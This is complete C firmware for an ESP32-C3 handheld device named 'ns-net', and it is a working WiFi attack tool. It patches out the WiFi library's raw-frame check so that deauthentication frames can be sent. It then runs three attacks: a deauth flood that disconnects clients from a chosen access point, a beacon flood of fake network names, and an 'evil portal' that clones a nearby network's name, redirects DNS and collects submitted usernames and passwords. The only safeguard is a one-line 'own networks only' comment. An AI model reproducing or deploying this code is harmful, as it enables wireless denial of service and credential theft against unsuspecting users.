/*
 * ns-net — ESP32-C3 SuperMini
 * BTN: GPIO0=DOWN  GPIO1=SEL  GPIO2=UP
 * OLED 0.96" I2C  SDA=8 SCL=9
 * FOR USE ON YOUR OWN NETWORKS ONLY.
 */

#include <string.h>
#include <stdlib.h>
#include <stdio.h>
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "freertos/semphr.h"
#include "esp_wifi.h"

/* Force sanity check to always pass */
int ieee80211_raw_frame_sanity_check(int32_t a, int32_t b, int32_t c) {
    (void)a; (void)b; (void)c;
    return 0;
}

/* 绕过 IDF 库对 Deauth 帧的拦截 */
#include "esp_wifi_types.h"
#include "esp_event.h"
#include "esp_system.h"
#include "esp_random.h"
#include "esp_netif.h"
#include "esp_http_server.h"
#include "nvs_flash.h"
#include "driver/gpio.h"
#include "driver/i2c.h"
#include "lwip/sockets.h"

#define SDA_PIN     8
#define SCL_PIN     9
#define BTN_DOWN    GPIO_NUM_0
#define BTN_SEL     GPIO_NUM_1
#define BTN_UP      GPIO_NUM_2
#define DEBOUNCE_MS 60
#define IDLE_MS     8000

#define MAX_APS   20
#define SSID_LEN  33

/* ═══ SSD1306 ═══ */
static uint8_t obuf[1024];
static void i2c_send(uint8_t *d,size_t n){
    i2c_cmd_handle_t h=i2c_cmd_link_create();
    i2c_master_start(h);
    i2c_master_write_byte(h,(0x3C<<1)|I2C_MASTER_WRITE,1);
    i2c_master_write(h,d,n,1);
    i2c_master_stop(h);
    i2c_master_cmd_begin(I2C_NUM_0,h,pdMS_TO_TICKS(100));
    i2c_cmd_link_delete(h);
}
static void ocmd(uint8_t c){uint8_t b[2]={0x00,c};i2c_send(b,2);}
static void oled_init(void){
    i2c_config_t cfg={
        .mode=I2C_MODE_MASTER,.sda_io_num=SDA_PIN,.scl_io_num=SCL_PIN,
        .sda_pullup_en=GPIO_PULLUP_ENABLE,.scl_pullup_en=GPIO_PULLUP_ENABLE,
        .master.clk_speed=400000,
    };
    i2c_param_config(I2C_NUM_0,&cfg);
    i2c_driver_install(I2C_NUM_0,I2C_MODE_MASTER,0,0,0);
    vTaskDelay(pdMS_TO_TICKS(50));
    uint8_t s[]={0xAE,0xD5,0x80,0xA8,0x3F,0xD3,0x00,0x40,
                 0x8D,0x14,0x20,0x00,0xA1,0xC8,0xDA,0x12,
                 0x81,0xCF,0xD9,0xF1,0xDB,0x40,0xA4,0xA6,0xAF};
    for(int i=0;i<(int)sizeof(s);i++) ocmd(s[i]);
    memset(obuf,0,1024);
}
static void oled_flush(void){
    ocmd(0x21);ocmd(0);ocmd(127);ocmd(0x22);ocmd(0);ocmd(7);
    uint8_t p[17];p[0]=0x40;
    for(int i=0;i<1024;i+=16){memcpy(p+1,obuf+i,16);i2c_send(p,17);}
}
static void oled_clear(void){memset(obuf,0,1024);}
static void opx(int x,int y,uint8_t v){
    if(x<0||x>127||y<0||y>63)return;
    if(v) obuf[(y/8)*128+x]|=(1<<(y%8));
    else  obuf[(y/8)*128+x]&=~(1<<(y%8));
}
static void ohline(int y){for(int i=0;i<128;i++)opx(i,y,1);}
static void orect(int x,int y,int w,int h,uint8_t v){
    for(int i=x;i<x+w;i++)for(int j=y;j<y+h;j++)opx(i,j,v);
}

/* ═══ FONT ═══ */
static const uint8_t F5[][5]={
{0,0,0,0,0},{0,0,95,0,0},{0,7,0,7,0},{20,127,20,127,20},
{36,42,127,42,18},{35,19,8,100,98},{54,73,85,34,80},{0,5,3,0,0},
{0,28,34,65,0},{0,65,34,28,0},{8,42,28,42,8},{8,8,62,8,8},
{0,80,48,0,0},{8,8,8,8,8},{0,96,96,0,0},{32,16,8,4,2},
{62,81,73,69,62},{0,66,127,64,0},{66,97,81,73,70},{33,65,69,75,49},
{24,20,18,127,16},{39,69,69,69,57},{60,74,73,73,48},{1,113,9,5,3},
{54,73,73,73,54},{6,73,73,41,30},{0,54,54,0,0},{0,86,54,0,0},
{0,8,20,34,65},{20,20,20,20,20},{65,34,20,8,0},{2,1,81,9,6},
{50,73,121,65,62},{126,17,17,17,126},{127,73,73,73,54},{62,65,65,65,34},
{127,65,65,34,28},{127,73,73,73,65},{127,9,9,9,1},{62,65,73,73,122},
{127,8,8,8,127},{0,65,127,65,0},{32,64,65,63,1},{127,8,20,34,65},
{127,64,64,64,64},{127,2,4,2,127},{127,4,8,16,127},{62,65,65,65,62},
{127,9,9,9,6},{62,65,81,33,94},{127,9,25,41,70},{70,73,73,73,49},
{1,1,127,1,1},{63,64,64,64,63},{31,32,64,32,31},{63,64,56,64,63},
{99,20,8,20,99},{7,8,112,8,7},{97,81,73,69,67},{0,127,65,65,0},
{2,4,8,16,32},{0,65,65,127,0},{4,2,1,2,4},{64,64,64,64,64},
{0,1,2,4,0},{32,84,84,84,120},{127,72,68,68,56},{56,68,68,68,32},
{56,68,68,72,127},{56,84,84,84,24},{8,126,9,1,2},{8,20,84,84,60},
{127,8,4,4,120},{0,68,125,64,0},{32,64,68,61,0},{0,127,16,40,68},
{0,65,127,64,0},{124,4,24,4,120},{124,8,4,4,120},{56,68,68,68,56},
{124,20,20,20,8},{8,20,20,24,124},{124,8,4,4,8},{72,84,84,84,32},
{4,63,68,64,32},{60,64,64,32,124},{28,32,64,32,28},{60,64,48,64,60},
{68,40,16,40,68},{12,80,80,80,60},{68,100,84,76,68},
};
static void ochar_si(int x,int y,char c,int s,bool inv){
    if(c<0x20||c>'z')return;
    const uint8_t *g=F5[c-0x20];
    for(int col=0;col<5;col++)
        for(int row=0;row<7;row++){
            uint8_t v=((g[col]>>row)&1);
            if(inv)v=!v;
            if(v||inv)
                for(int sx=0;sx<s;sx++)
                    for(int sy=0;sy<s;sy++)
                        opx(x+col*s+sx,y+row*s+sy,v);
        }
}
static int ostr_w(const char *s,int sc){int w=0;while(*s++){w+=(5*sc+sc);}return w;}
static void ostr_si(int x,int y,const char *s,int sc,bool inv){
    if(inv){int w=ostr_w(s,sc);orect(x-1,y-1,w+2,7*sc+2,1);}
    while(*s){ochar_si(x,y,*s++,sc,inv);x+=(5*sc+sc);}
}

/* ═══ IDLE MATRIX ═══ */
#define MAT_COLS 16
#define MAT_ROWS 8
static uint8_t mat_col_y[MAT_COLS];
static uint8_t mat_col_spd[MAT_COLS];
static void mat_init(void){
    for(int i=0;i<MAT_COLS;i++){
        mat_col_y[i]=esp_random()%(MAT_ROWS*8);
        mat_col_spd[i]=1+(esp_random()%2);
    }
}
static void mat_step(void){
    for(int i=0;i<MAT_COLS;i++){
        mat_col_y[i]+=mat_col_spd[i];
        if(mat_col_y[i]>MAT_ROWS*8+4){
            mat_col_y[i]=0;
            mat_col_spd[i]=1+(esp_random()%2);
        }
    }
}
static void mat_draw(void){
    for(int c=0;c<MAT_COLS;c++){
        int x = 66 + c*4;
        int yhead = mat_col_y[c];
        for(int r=0;r<MAT_ROWS*8;r++){
            int y = 64 - (yhead - r);
            if(y<10||y>62) continue;
            int dist = yhead - r;
            if(dist<0) continue;
            uint8_t bright;
            if(dist<6) bright=1;
            else if(dist<14) bright=(r&1);
            else continue;
            opx(x + (r&1), y, bright);
            opx(x + 1, y, bright);
        }
    }
}

/* ═══ WHEEL ═══ */
static float sel_anim=0.0f;
static int   sel_idx=0;
static void draw_wheel(const char **items,int count,const char *title){
    ostr_si(2,0,title,1,false);
    ohline(9);
    for(int off=-2; off<=1; off++){
        float rel = (float)(sel_idx+off) - sel_anim;
        int idx = sel_idx+off;
        if(idx<0||idx>=count) continue;
        int y = 30 + (int)(rel*20.0f);
        if(y<-12||y>60) continue;
        bool is_sel = (off==0);
        int sc = is_sel ? 2 : 1;
        int x = is_sel ? 6 : 14;
        if(is_sel){
            orect(0,y-3,128,15,1);
            ostr_si(x,y,items[idx],sc,true);
        } else {
            ostr_si(x,y,items[idx],sc,false);
        }
    }
    char buf[24]; snprintf(buf,sizeof(buf),"%d/%d",sel_idx+1,count);
    ostr_si(96,0,buf,1,false);
}

/* ═══ WIFI ═══ */
typedef struct {
    char    ssid[SSID_LEN];
    uint8_t bssid[6];
    uint8_t ch;
    int8_t  rssi;
} ap_t;

static ap_t  aps[MAX_APS];
static int   ap_count=0;
static SemaphoreHandle_t wifi_mtx;

static esp_netif_t *ap_netif = NULL;
static volatile bool dns_run = false;
static TaskHandle_t dns_h = NULL;
static void promisc_rx(void *buf, wifi_promiscuous_pkt_type_t type) { (void)buf; (void)type; }

static uint8_t deauth_pkt[26]={
    0xC0,0x00,0x3A,0x01,
    0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,
    0x00,0x00,0x00,0x00,0x00,0x00,
    0x00,0x00,0x00,0x00,0x00,0x00,
    0x00,0x00,
    0x07,0x00
};
static uint8_t beacon_pkt[200];
static int     beacon_len=0;

static void build_beacon(const char *ssid,const uint8_t *bssid,uint8_t ch){
    int i=0;
    beacon_pkt[i++]=0x80;beacon_pkt[i++]=0x00;
    beacon_pkt[i++]=0x00;beacon_pkt[i++]=0x00;
    for(int j=0;j<6;j++) beacon_pkt[i++]=0xFF;
    for(int j=0;j<6;j++) beacon_pkt[i++]=bssid[j];
    for(int j=0;j<6;j++) beacon_pkt[i++]=bssid[j];
    beacon_pkt[i++]=0;beacon_pkt[i++]=0;
    for(int j=0;j<8;j++) beacon_pkt[i++]=0;
    beacon_pkt[i++]=0x64;beacon_pkt[i++]=0x00;
    beacon_pkt[i++]=0x01;beacon_pkt[i++]=0x04;
    uint8_t sl=(uint8_t)strlen(ssid);
    beacon_pkt[i++]=0x00;beacon_pkt[i++]=sl;
    memcpy(beacon_pkt+i,ssid,sl);i+=sl;
    beacon_pkt[i++]=0x01;beacon_pkt[i++]=0x08;
    beacon_pkt[i++]=0x82;beacon_pkt[i++]=0x84;beacon_pkt[i++]=0x8B;beacon_pkt[i++]=0x96;
    beacon_pkt[i++]=0x24;beacon_pkt[i++]=0x30;beacon_pkt[i++]=0x48;beacon_pkt[i++]=0x6C;
    beacon_pkt[i++]=0x03;beacon_pkt[i++]=0x01;beacon_pkt[i++]=ch;
    beacon_len=i;
}

static const char *funny_base[]={
    "FBI Surveillance Van","Not A Virus","Definitely Not FBI",
    "Pretty Fly For A WiFi","Get Your Own WiFi","Abraham Linksys",
    "Bill Wi The Science Fi","Martin Router King","Wu-Tang LAN",
    "Silence Of The LANs","The LAN Before Time","No More Mr WiFi",
    "Lord Of The Pings","404 Network Unavailable","dElEtE tHiS",
    "Mom Use This One","The Promised LAN","Hidden Network",
};
#define N_FUNNY (sizeof(funny_base)/sizeof(funny_base[0]))
static char funny_buf[36];
static const char *make_funny_ssid(uint32_t idx){
    const char *base=funny_base[idx%N_FUNNY];
    char c1='A'+(esp_random()%26);
    char c2='0'+(esp_random()%10);
    snprintf(funny_buf,sizeof(funny_buf),"%.28s-%c%c",base,c1,c2);
    return funny_buf;
}

typedef enum { ATK_NONE=0, ATK_DEAUTH_AP, ATK_BEACON_SPAM } atk_t;
static atk_t   atk_mode=ATK_NONE;
static volatile bool atk_active=false;
static volatile uint32_t atk_sent=0;
static int     atk_ap=0;
static uint32_t beacon_idx=0;

static void attack_task(void *arg){
    while(1){
        if(!atk_active){vTaskDelay(pdMS_TO_TICKS(100));continue;}
        xSemaphoreTake(wifi_mtx,portMAX_DELAY);
        if(atk_mode==ATK_DEAUTH_AP){
            esp_wifi_set_promiscuous(true);
            esp_wifi_set_channel(aps[atk_ap].ch,WIFI_SECOND_CHAN_NONE);
            vTaskDelay(pdMS_TO_TICKS(5));
            /* direction 1: kick clients (DA=bcast) */
            memcpy(deauth_pkt+4,(uint8_t[]){0xFF,0xFF,0xFF,0xFF,0xFF,0xFF},6);
            memcpy(deauth_pkt+10,aps[atk_ap].bssid,6);
            memcpy(deauth_pkt+16,aps[atk_ap].bssid,6);
            for(int j=0;j<32;j++){
                esp_err_t e=esp_wifi_80211_tx(WIFI_IF_STA,deauth_pkt,sizeof(deauth_pkt),false);
                if(e==ESP_OK) atk_sent++;
                else if(atk_sent==0) printf("deauth tx err=%d\n",(int)e);
                vTaskDelay(pdMS_TO_TICKS(1));
            }
            /* direction 2: AP sees client left (DA=AP, SA=bcast) */
            memcpy(deauth_pkt+4,aps[atk_ap].bssid,6);
            memcpy(deauth_pkt+10,(uint8_t[]){0xFF,0xFF,0xFF,0xFF,0xFF,0xFF},6);
            memcpy(deauth_pkt+16,aps[atk_ap].bssid,6);
            for(int j=0;j<32;j++){
                esp_err_t e=esp_wifi_80211_tx(WIFI_IF_STA,deauth_pkt,sizeof(deauth_pkt),false);
                if(e==ESP_OK) atk_sent++;
                else if(atk_sent==0) printf("deauth tx err=%d\n",(int)e);
                vTaskDelay(pdMS_TO_TICKS(1));
            }
        } else if(atk_mode==ATK_BEACON_SPAM){
            esp_wifi_set_promiscuous(true);
            for(int b=0;b<6;b++){
                uint8_t fb[6];
                fb[0]=0x02;
                for(int j=1;j<6;j++) fb[j]=esp_random()&0xFF;
                const char *name=make_funny_ssid(beacon_idx++);
                uint8_t ch=(uint8_t)((esp_random()%11)+1);
                esp_wifi_set_channel(ch,WIFI_SECOND_CHAN_NONE);
                build_beacon(name,fb,ch);
                esp_err_t e=esp_wifi_80211_tx(WIFI_IF_STA,beacon_pkt,beacon_len,false);
                if(e==ESP_OK) atk_sent++;
                vTaskDelay(pdMS_TO_TICKS(4));
            }
        }
        xSemaphoreGive(wifi_mtx);
        vTaskDelay(pdMS_TO_TICKS(40));
    }
}

/* ═══ EVIL PORTAL ═══ */
static const char *portal_html =
"<html><head><title>WiFi Login</title><style>body{font-family:sans-serif;"
"text-align:center;margin-top:60px}input{border:1px solid #ccc;padding:10px;"
"width:240px;display:block;margin:8px auto;border-radius:4px}"
".btn{background:#2a7;color:#fff;border:0;padding:10px 40px;border-radius:4px}"
"</style></head><body><h2>Network Login Required</h2>"
"<form method=POST action=/creds>"
"<input name=user placeholder='Username or Email'>"
"<input name=pass type=password placeholder='Password'>"
"<br><button class=btn type=submit>Connect</button></form></body></html>";

#define MAX_CREDS 8
static char creds_buf[MAX_CREDS][128];
static volatile int  creds_count=0;
static httpd_handle_t http_server=NULL;

static esp_err_t portal_get_handler(httpd_req_t *req){
    httpd_resp_set_type(req,"text/html");
    httpd_resp_send(req,portal_html,strlen(portal_html));
    return ESP_OK;
}
static esp_err_t creds_post_handler(httpd_req_t *req){
    char buf[200];
    int len=httpd_req_recv(req,buf,sizeof(buf)-1);
    if(len>0){
        buf[len]=0;
        int slot=creds_count%MAX_CREDS;
        snprintf(creds_buf[slot],sizeof(creds_buf[slot]),"%.127s",buf);
        creds_count++;
    }
    httpd_resp_set_status(req,"302 Found");
    httpd_resp_set_hdr(req,"Location","http://192.168.4.1/");
    httpd_resp_send(req,NULL,0);
    return ESP_OK;
}
static void dns_task(void *arg){
    int sock=socket(AF_INET,SOCK_DGRAM,IPPROTO_UDP);
    struct sockaddr_in sa={.sin_family=AF_INET,.sin_port=htons(53),.sin_addr.s_addr=INADDR_ANY};
    bind(sock,(struct sockaddr*)&sa,sizeof(sa));
    struct timeval tv={.tv_sec=0,.tv_usec=200000};
    setsockopt(sock,SOL_SOCKET,SO_RCVTIMEO,&tv,sizeof(tv));
    uint8_t pkt[512];
    struct sockaddr_in client;
    socklen_t clen=sizeof(client);
    while(dns_run){
        int n=recvfrom(sock,pkt,sizeof(pkt),0,(struct sockaddr*)&client,&clen);
        if(n<12) continue;
        uint8_t resp[512];
        memcpy(resp,pkt,n);
        resp[2]|=0x80; resp[7]=1;
        int rlen=n;
        resp[rlen++]=0xC0;resp[rlen++]=0x0C;
        resp[rlen++]=0x00;resp[rlen++]=0x01;
        resp[rlen++]=0x00;resp[rlen++]=0x01;
        resp[rlen++]=0x00;resp[rlen++]=0x00;resp[rlen++]=0x00;resp[rlen++]=0x3C;
        resp[rlen++]=0x00;resp[rlen++]=0x04;
        resp[rlen++]=192;resp[rlen++]=168;resp[rlen++]=4;resp[rlen++]=1;
        sendto(sock,resp,rlen,0,(struct sockaddr*)&client,clen);
    }
    close(sock);
    vTaskDelete(NULL);
}
static char evil_ssid[33]="FreeWiFi";
static void start_evil_portal(const char *ssid){
    esp_wifi_set_promiscuous(false);
    if (!ap_netif) ap_netif = esp_netif_create_default_wifi_ap();
    esp_wifi_set_mode(WIFI_MODE_AP);
    wifi_config_t apcfg={0};
    strncpy((char*)apcfg.ap.ssid,ssid,32);
    apcfg.ap.ssid_len=strlen(ssid);
    apcfg.ap.authmode=WIFI_AUTH_OPEN;
    apcfg.ap.max_connection=4;
    apcfg.ap.channel=1;
    esp_wifi_set_config(WIFI_IF_AP,&apcfg);
    esp_netif_dhcps_start(ap_netif);
    httpd_config_t hcfg=HTTPD_DEFAULT_CONFIG();
    hcfg.lru_purge_enable=true;
    if(httpd_start(&http_server,&hcfg)==ESP_OK){
        httpd_uri_t root={.uri="/",.method=HTTP_GET,.handler=portal_get_handler};
        httpd_uri_t cred={.uri="/creds",.method=HTTP_POST,.handler=creds_post_handler};
        httpd_uri_t gen204={.uri="/generate_204",.method=HTTP_GET,.handler=portal_get_handler};
        httpd_uri_t hotspot={.uri="/hotspot-detect.html",.method=HTTP_GET,.handler=portal_get_handler};
        httpd_register_uri_handler(http_server,&root);
        httpd_register_uri_handler(http_server,&cred);
        httpd_register_uri_handler(http_server,&gen204);
        httpd_register_uri_handler(http_server,&hotspot);
    }
    dns_run=true;
    xTaskCreate(dns_task,"dns",4096,NULL,3,&dns_h);
}
static void stop_evil_portal(void){
    dns_run=false;
    if(dns_h){ vTaskDelay(pdMS_TO_TICKS(300)); dns_h=NULL; }
    if(http_server){httpd_stop(http_server);http_server=NULL;}
    if (ap_netif) esp_netif_dhcps_stop(ap_netif);
    esp_wifi_set_mode(WIFI_MODE_STA);
    vTaskDelay(pdMS_TO_TICKS(100));
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(promisc_rx);
}

/* ═══ SCAN + BG ═══ */
static const char *ap_names[MAX_APS];
static char ap_name_buf[MAX_APS][20];
static void rebuild_ap_names(void){
    for(int i=0;i<ap_count;i++){
        snprintf(ap_name_buf[i],sizeof(ap_name_buf[i]),"%.14s",aps[i].ssid);
        ap_names[i]=ap_name_buf[i];
    }
}
static void do_scan(void){
    wifi_scan_config_t cfg={.ssid=NULL,.bssid=NULL,.channel=0,.show_hidden=true};
    esp_wifi_scan_start(&cfg,true);
    uint16_t n=MAX_APS;
    wifi_ap_record_t rec[MAX_APS];
    esp_wifi_scan_get_ap_records(&n,rec);
    xSemaphoreTake(wifi_mtx,portMAX_DELAY);
    ap_count=(int)n;
    for(int i=0;i<ap_count;i++){
        memcpy(aps[i].ssid,rec[i].ssid,SSID_LEN);
        memcpy(aps[i].bssid,rec[i].bssid,6);
        aps[i].ch=rec[i].primary;aps[i].rssi=rec[i].rssi;
    }
    xSemaphoreGive(wifi_mtx);
    rebuild_ap_names();
}

typedef enum { JOB_NONE=0, JOB_SCAN, JOB_START_AP, JOB_STOP_AP } job_t;
static volatile job_t job_req=JOB_NONE;
static volatile bool  job_done=false;
static volatile bool  scan_found=false;
static void bg_task(void *arg){
    while(1){
        if(job_req==JOB_NONE){ vTaskDelay(pdMS_TO_TICKS(50)); continue; }
        job_t j=job_req; job_req=JOB_NONE;
        if(j==JOB_SCAN){ do_scan(); scan_found=(ap_count>0); }
        else if(j==JOB_START_AP){ start_evil_portal(evil_ssid); }
        else if(j==JOB_STOP_AP){ stop_evil_portal(); }
        job_done=true;
    }
}

/* ═══ SCREENS ═══ */
typedef enum {
    SCR_HOME, SCR_SCAN, SCR_AP_LIST, SCR_DEAUTH_RUN, SCR_BEACON_RUN,
    SCR_EVIL_START, SCR_EVIL_RUN,
} scr_t;

static scr_t scr=SCR_HOME;
static const char *home_items[]={"Deauth AP","Beacon Flood","Evil Portal"};
#define HOME_N 3
static int pending_action=0;

static TickType_t last_btn[3]={0};
static TickType_t last_repeat[3]={0};
static bool btn_was_down[3]={0};
static bool btn(gpio_num_t pin,int i){
    bool down = !gpio_get_level(pin);
    TickType_t n = xTaskGetTickCount();
    bool pressed = false;
    if(down && !btn_was_down[i]){
        pressed = true;
        last_btn[i] = n;
        last_repeat[i] = n;
    } else if(down && btn_was_down[i]){
        if((n-last_btn[i])>pdMS_TO_TICKS(400) &&
           (n-last_repeat[i])>pdMS_TO_TICKS(120)){
            pressed = true;
            last_repeat[i] = n;
        }
    }
    btn_was_down[i] = down;
    return pressed;
}
static void titlebar(const char *t){ostr_si(2,0,t,1,false);ohline(9);}

static void ui_task(void *arg){
    mat_init();
    TickType_t last_input=xTaskGetTickCount();
    bool idle_on=false;
    uint32_t last_mat=0;
    bool was_moving=false;
    bool force_first=true;

    while(1){
        bool up =btn(BTN_UP,  2);
        bool dn =btn(BTN_DOWN,0);
        bool sel=btn(BTN_SEL, 1);
        bool any_btn = up||dn||sel;
        uint32_t now=xTaskGetTickCount();
        if(any_btn) last_input=now;

        bool need_flush=false;
        bool moving=false;

        float target=(float)sel_idx;
        if(sel_anim!=target){
            float d=target-sel_anim;
            if(d> 0.04f||d<-0.04f){ sel_anim+=d*0.30f; moving=true; }
            else { sel_anim=target; need_flush=true; }
        }
        if(was_moving && !moving) need_flush=true;
        was_moving=moving;

        bool want_idle = (scr==SCR_HOME) && ((now-last_input)>pdMS_TO_TICKS(IDLE_MS));
        if(want_idle){
            if(!idle_on){ idle_on=true; mat_init(); last_mat=0; need_flush=true; }
        } else {
            idle_on=false;
        }

        oled_clear();

        if(idle_on){
            ostr_si(2,0,"ns-net",1,false);
            ohline(9);
            mat_draw();
            ostr_si(2,55,"press any",1,false);
            if(now-last_mat > pdMS_TO_TICKS(120)){
                mat_step();
                last_mat=now;
                need_flush=true;
            }
        } else {
            switch(scr){
            case SCR_HOME:
                draw_wheel(home_items,HOME_N,"ns-net");
                if(up && sel_idx>0){ sel_idx--; need_flush=true; }
                if(dn && sel_idx<HOME_N-1){ sel_idx++; need_flush=true; }
                if(sel){
                    pending_action=sel_idx;
                    if(pending_action==1){
                        atk_sent=0; beacon_idx=0;
                        atk_mode=ATK_BEACON_SPAM; atk_active=true;
                        scr=SCR_BEACON_RUN; need_flush=true;
                    } else {
                        job_req=JOB_SCAN; job_done=false;
                        scr=SCR_SCAN; need_flush=true;
                    }
                    sel_idx=0; sel_anim=0;
                }
                break;
            case SCR_SCAN:{
                static int spin=0;
                if(++spin>3) spin=0;
                const char *dots[]={"   "," . "," ..","..."};
                titlebar("Scanning");
                ostr_si(4,24,dots[spin],1,false);
                need_flush=true;
                if(job_done){
                    job_done=false;
                    if(pending_action==2 && !scan_found) scr=SCR_HOME;
                    else { scr=SCR_AP_LIST; sel_idx=0; sel_anim=0; }
                    need_flush=true;
                }
                break;
            }
            case SCR_AP_LIST:
                if(ap_count==0){
                    titlebar("No APs");ostr_si(4,24,"none found",1,false);
                    if(sel){ scr=SCR_HOME; sel_idx=0; sel_anim=0; need_flush=true; }
                    break;
                }
                draw_wheel(ap_names,ap_count,"Pick AP");
                {
                    char info[24];
                    snprintf(info,sizeof(info),"ch%d %ddBm",
                        aps[sel_idx].ch,aps[sel_idx].rssi);
                    ostr_si(2,58,info,1,false);
                }
                if(up && sel_idx>0){ sel_idx--; need_flush=true; }
                if(dn && sel_idx<ap_count-1){ sel_idx++; need_flush=true; }
                if(sel){
                    atk_ap=sel_idx;
                    if(pending_action==0){
                        atk_sent=0;
                        atk_mode=ATK_DEAUTH_AP; atk_active=true;
                        scr=SCR_DEAUTH_RUN;
                    } else if(pending_action==2){
                        strncpy(evil_ssid,aps[atk_ap].ssid,32);
                        job_req=JOB_START_AP; job_done=false;
                        scr=SCR_EVIL_START;
                    }
                    sel_idx=0; sel_anim=0; need_flush=true;
                }
                break;
            case SCR_DEAUTH_RUN:{
                titlebar("Deauth AP");
                char buf[24];
                snprintf(buf,sizeof(buf),"%.14s",aps[atk_ap].ssid);
                ostr_si(0,12,buf,1,false);
                snprintf(buf,sizeof(buf),"ch%d",aps[atk_ap].ch);
                ostr_si(0,22,buf,1,false);
                snprintf(buf,sizeof(buf),"Sent: %lu",(unsigned long)atk_sent);
                ostr_si(0,34,buf,1,false);
                ostr_si(0,52,"OK = exit",1,false);
                static uint32_t last_cnt=0xFFFFFFFF;
                if(atk_sent!=last_cnt){ last_cnt=atk_sent; need_flush=true; }
                if(sel){ atk_active=false; atk_mode=ATK_NONE; scr=SCR_HOME; sel_idx=0; sel_anim=0; need_flush=true; }
                break;
            }
            case SCR_BEACON_RUN:{
                titlebar("Beacon Flood");
                char buf[24];
                snprintf(buf,sizeof(buf),"Sent: %lu",(unsigned long)atk_sent);
                ostr_si(0,14,buf,1,false);
                ostr_si(0,26,funny_base[beacon_idx%N_FUNNY],1,false);
                ostr_si(0,52,"OK = exit",1,false);
                static uint32_t last_cnt2=0xFFFFFFFF;
                if(atk_sent!=last_cnt2){ last_cnt2=atk_sent; need_flush=true; }
                if(sel){ atk_active=false; atk_mode=ATK_NONE; scr=SCR_HOME; sel_idx=0; sel_anim=0; need_flush=true; }
                break;
            }
            case SCR_EVIL_START:{
                titlebar("Evil Portal");
                ostr_si(4,24,"Starting AP...",1,false);
                need_flush=true;
                if(job_done){ job_done=false; scr=SCR_EVIL_RUN; need_flush=true; }
                break;
            }
            case SCR_EVIL_RUN:{
                titlebar("Evil Portal");
                char buf[24];
                snprintf(buf,sizeof(buf),"SSID:%.12s",evil_ssid);
                ostr_si(0,12,buf,1,false);
                snprintf(buf,sizeof(buf),"Creds: %d",creds_count);
                ostr_si(0,24,buf,1,false);
                if(creds_count>0)
                    ostr_si(0,36,creds_buf[(creds_count-1)%MAX_CREDS],1,false);
                ostr_si(0,52,"OK = exit",1,false);
                static int last_creds=-1;
                if(creds_count!=last_creds){ last_creds=creds_count; need_flush=true; }
                if(sel){ job_req=JOB_STOP_AP; job_done=false; scr=SCR_HOME; sel_idx=0; sel_anim=0; need_flush=true; }
                break;
            }
            }
        }

        if(force_first || need_flush || moving){
            oled_flush();
            force_first=false;
        }
        vTaskDelay(pdMS_TO_TICKS(moving?16:40));
    }
}

/* ═══ MAIN ═══ */
void app_main(void){
    nvs_flash_init();
    gpio_config_t io={
        .pin_bit_mask=(1ULL<<BTN_UP)|(1ULL<<BTN_DOWN)|(1ULL<<BTN_SEL),
        .mode=GPIO_MODE_INPUT,.pull_up_en=GPIO_PULLUP_ENABLE,
        .pull_down_en=GPIO_PULLDOWN_DISABLE,.intr_type=GPIO_INTR_DISABLE,
    };
    gpio_config(&io);

    oled_init();
    oled_clear();
    /* boot splash */
    ostr_si(4,10,"ns-net",2,false);
    ostr_si(4,32,"booting...",1,false);
    oled_flush();
    vTaskDelay(pdMS_TO_TICKS(300));

    esp_netif_init();
    esp_event_loop_create_default();
    esp_netif_create_default_wifi_sta();

    wifi_init_config_t wc=WIFI_INIT_CONFIG_DEFAULT();
    esp_wifi_init(&wc);
    esp_wifi_set_storage(WIFI_STORAGE_RAM);
    esp_wifi_set_mode(WIFI_MODE_STA);
    esp_wifi_start();
    esp_wifi_connect();
    vTaskDelay(pdMS_TO_TICKS(500));
    esp_wifi_disconnect();
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(promisc_rx);

    wifi_mtx=xSemaphoreCreateMutex();
    xTaskCreate(attack_task,"atk",6144,NULL,5,NULL);
    xTaskCreate(bg_task,    "bg", 6144,NULL,3,NULL);
    xTaskCreate(ui_task,    "ui", 8192,NULL,4,NULL);
}
